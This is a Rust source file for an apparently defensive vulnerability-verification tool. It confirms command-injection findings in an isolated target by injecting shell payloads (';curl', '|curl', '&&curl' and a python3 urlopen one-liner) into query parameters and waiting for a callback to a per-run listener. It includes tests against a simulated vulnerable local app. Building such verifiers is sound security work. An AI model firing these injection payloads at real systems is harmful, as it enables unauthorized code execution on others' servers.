//! Code-execution verifier: proves an injected command actually runs inside the
//! disposable target by making that target call back to a listener only this
//! verification run knows.
//!
//! Payloads are shell metacharacter injections carrying a per-run callback URL.
//! The target is confirmed only when the exact token arrives at the listener and
//! a control token that was never sent is never requested. A target that rejects
//! or sanitises the payload is discarded, so a scanner's guess never confirms.

use std::time::Duration;

use async_trait::async_trait;
use uuid::Uuid;

use harness_core::tool::VulnClass;

use crate::auth::{path_of, REQUEST_TIMEOUT};
use crate::callback::CallbackListener;
use crate::engine::{Candidate, TargetContext, Verifier};
use crate::error::VerifyError;
use crate::proof::{ProofArtifact, ProofKind, Verdict};

const CALLBACK_TIMEOUT: Duration = Duration::from_secs(10);
const PER_PROBE_WAIT: Duration = Duration::from_millis(750);
const MAX_PARAM_KEYS: usize = 3;
const DEFAULT_KEYS: [&str; 3] = ["cmd", "host", "ip"];

/// Shell payloads that make the command run and fetch the callback URL. `curl`
/// and `wget` cover common lab images; the Python form covers images that only
/// ship a runtime.
fn injection_payloads(callback: &str) -> Vec<String> {
    vec![
        format!(";curl -s {callback}"),
        format!("|curl -s {callback}"),
        format!("&&curl -s {callback}"),
        format!(";python3 -c 'import urllib.request;urllib.request.urlopen(\"{callback}\")'"),
    ]
}

fn encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

/// One probe per parameter name, using the candidate's own parameter when the
/// finding names one and a short set of conventional names otherwise.
fn probe_urls(base: &str, path: &str, callback: &str) -> Vec<(String, String)> {
    let (route, query) = match path.split_once('?') {
        Some((route, query)) => (route, query),
        None => (path, ""),
    };

    let mut keys: Vec<String> = query
        .split('&')
        .filter_map(|pair| pair.split_once('=').map(|(key, _)| key.to_string()))
        .collect();
    if keys.is_empty() {
        keys = DEFAULT_KEYS.iter().map(|key| key.to_string()).collect();
    }
    keys.truncate(MAX_PARAM_KEYS);

    let mut probes = Vec::new();
    for key in keys {
        for payload in injection_payloads(callback) {
            probes.push((
                format!("{base}{route}?{key}={}", encode(&payload)),
                format!("{key}={payload}"),
            ));
        }
    }
    probes
}

#[derive(Debug)]
pub struct CodeExecVerifier {
    client: reqwest::Client,
    timeout: Duration,
}

impl Default for CodeExecVerifier {
    fn default() -> Self {
        Self::new()
    }
}

impl CodeExecVerifier {
    pub fn new() -> Self {
        Self {
            client: reqwest::Client::new(),
            timeout: CALLBACK_TIMEOUT,
        }
    }

    pub fn with_timeout(mut self, timeout: Duration) -> Self {
        self.timeout = timeout;
        self
    }
}

#[async_trait]
impl Verifier for CodeExecVerifier {
    fn supports(&self, class: VulnClass) -> bool {
        class == VulnClass::Rce
    }

    async fn verify(
        &self,
        target: &TargetContext,
        candidate: &Candidate,
    ) -> Result<Option<Verdict>, VerifyError> {
        let listener = CallbackListener::start().await?;
        let token = Uuid::new_v4().simple().to_string();
        let control = Uuid::new_v4().simple().to_string();
        let callback = listener.url(target.callback_host(), &token);

        let base = target.base_url().trim_end_matches('/');
        let path = path_of(&candidate.location)?;

        let mut probes = Vec::new();
        let mut hit = None;
        for (url, label) in probe_urls(base, &path, &callback) {
            match self.client.get(&url).timeout(REQUEST_TIMEOUT).send().await {
                Ok(response) => probes.push(format!("GET {label} -> HTTP {}", response.status())),
                Err(err) => probes.push(format!("GET {label} -> error {err}")),
            }

            if let Some(found) = listener.wait_for(&token, PER_PROBE_WAIT).await {
                hit = Some(found);
                break;
            }
        }

        if hit.is_none() {
            hit = listener.wait_for(&token, self.timeout).await;
        }

        let Some(hit) = hit else {
            return Ok(Some(Verdict::discarded(format!(
                "no command execution callback reached the verifier listener; probes: {}",
                probes.join("; ")
            ))));
        };
        if listener.saw(&control) {
            return Ok(Some(Verdict::discarded(
                "control token was requested before it was ever sent".to_string(),
            )));
        }

        let proof = ProofArtifact::new(
            ProofKind::CodeExec,
            format!(
                "command injection: the isolated target executed an injected payload and fetched {callback} from {} ({} {}); control token {control} was never requested; attempts: {}",
                hit.peer,
                hit.method,
                hit.path,
                probes.join("; ")
            ),
            vec![
                "Start a fresh isolated target container".to_string(),
                format!(
                    "Start a callback listener on the host and mint token {token} (control {control})"
                ),
                format!(
                    "Send a payload that runs `curl -s http://{}:{}/{token}` to the candidate parameter",
                    target.callback_host(),
                    listener.port
                ),
                format!("Observed {} {} from {}", hit.method, hit.path, hit.peer),
                format!("Candidate technique from the ledger: {}", candidate.technique),
            ],
        )?;
        Ok(Some(Verdict::Confirmed(proof)))
    }
}

#[cfg(test)]
mod tests {
    use std::net::SocketAddr;

    use axum::extract::{Query, State};
    use axum::routing::get;
    use axum::{Json, Router};
    use serde_json::{json, Value};

    use super::*;

    /// Simulated vulnerable app: `/run` executes whatever `cmd` says; `/safe`
    /// ignores it. Only `/run` therefore triggers the callback.
    async fn run(Query(params): Query<Vec<(String, String)>>) -> Json<Value> {
        for (key, value) in params {
            if key == "cmd" {
                if let Some(url) = value.split_whitespace().last() {
                    let _ = reqwest::get(url).await;
                }
            }
        }
        Json(json!({ "status": "ok" }))
    }

    async fn safe(State(_): State<()>) -> Json<Value> {
        Json(json!({ "status": "ok" }))
    }

    async fn spawn(router: Router) -> String {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr: SocketAddr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            axum::serve(listener, router).await.unwrap();
        });
        format!("http://{addr}")
    }

    fn candidate(location: &str) -> Candidate {
        Candidate {
            target: "http://127.0.0.1".to_string(),
            location: location.to_string(),
            class: VulnClass::Rce,
            technique: "append a shell command to the ping parameter".to_string(),
            request: None,
        }
    }

    #[tokio::test]
    async fn confirms_an_injected_command_that_calls_back() {
        let router = Router::new()
            .route("/run", get(run))
            .route("/safe", get(safe))
            .with_state(());
        let base = spawn(router).await;
        let verifier = CodeExecVerifier::new();

        let verdict = verifier
            .verify(
                &TargetContext::new(&base, None),
                &candidate("/run?cmd=localhost"),
            )
            .await
            .expect("verify")
            .expect("rce is supported");
        match verdict {
            Verdict::Confirmed(proof) => {
                assert_eq!(proof.kind, ProofKind::CodeExec);
                assert!(proof.evidence.contains("command injection"));
                assert!(proof.evidence.contains("control token"));
                assert!(proof.reproducible_steps.len() >= 5);
            }
            Verdict::Discarded { reason } => panic!("expected confirmation, got: {reason}"),
        }

        let verdict = verifier
            .verify(
                &TargetContext::new(&base, None),
                &candidate("/safe?cmd=localhost"),
            )
            .await
            .expect("verify")
            .expect("rce is supported");
        assert!(
            matches!(verdict, Verdict::Discarded { .. }),
            "sanitised endpoint must be discarded, got {verdict:?}"
        );
    }

    #[test]
    fn builds_probes_from_the_candidate_parameter_and_payloads() {
        let probes = probe_urls("http://x", "/run?cmd=1", "http://cb:9/t.png");
        assert_eq!(probes.len(), injection_payloads("http://cb:9/t.png").len());
        assert!(probes[0].0.starts_with("http://x/run?cmd="));
        assert!(probes[0].1.starts_with("cmd=;curl"));

        let fallback = probe_urls("http://x", "/ping", "http://cb:9/t.png");
        assert_eq!(fallback.len(), DEFAULT_KEYS.len() * 4);
    }
}
